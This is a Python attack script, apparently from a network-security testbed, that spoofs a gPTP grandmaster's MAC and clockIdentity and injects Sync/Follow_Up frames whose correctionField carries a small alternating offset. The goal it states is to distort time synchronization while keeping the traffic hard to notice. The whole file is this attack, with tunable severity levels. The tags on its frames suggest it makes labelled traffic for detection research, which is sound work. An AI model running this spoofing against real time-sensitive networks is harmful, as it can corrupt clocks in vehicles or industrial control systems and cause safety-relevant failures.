#!/usr/bin/env python3
"""gPTP synchronization manipulation (P_I), masquerading (the stealthiest attack).
Spoofs the grandmaster MAC/clockIdentity and injects Sync/Follow_Up pairs whose correctionField
carries a small offset, slowly distorting time synchronization. Same EtherType 0x88F7, multicast
address and consecutive sequenceIds, so the PTP share of the traffic barely changes.

Usage: sudo python3 attacks/gptp_sync.py --level 1 --seconds 20
"""
import _boot, argparse, random
import config as C, common as m

def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--level", type=int, default=1, choices=[1, 2, 3, 4])
    ap.add_argument("--seconds", type=float, default=20)
    ap.add_argument("--iface", default=C.IFACE)
    a = ap.parse_args()
    off = C.LEVELS["P_I"][a.level]["offset_ns"]
    tx = m.Sender(a.iface)
    st = {"seq": random.randint(0, 0xffff)}
    def shot():
        s = st["seq"] & 0xffff
        sign = 1 if (s & 1) else -1                         # alternating drift
        tx.send(m.ptp_frame(0x0, s, tag=C.TAG["P_I"]))       # spoofed Sync
        tx.send(m.ptp_frame(0x8, s, correction_ns=sign * off, tag=C.TAG["P_I"]))  # manipulated Follow_Up
        st["seq"] += 1
    n = m.pace(C.PTP_SYNC_HZ, a.seconds, shot); tx.close()
    print(f"[P_I] level{a.level} offset=+-{off}ns @ {C.PTP_SYNC_HZ}Hz -> {n} msg-pairs in {a.seconds}s")

if __name__ == "__main__":
    main()
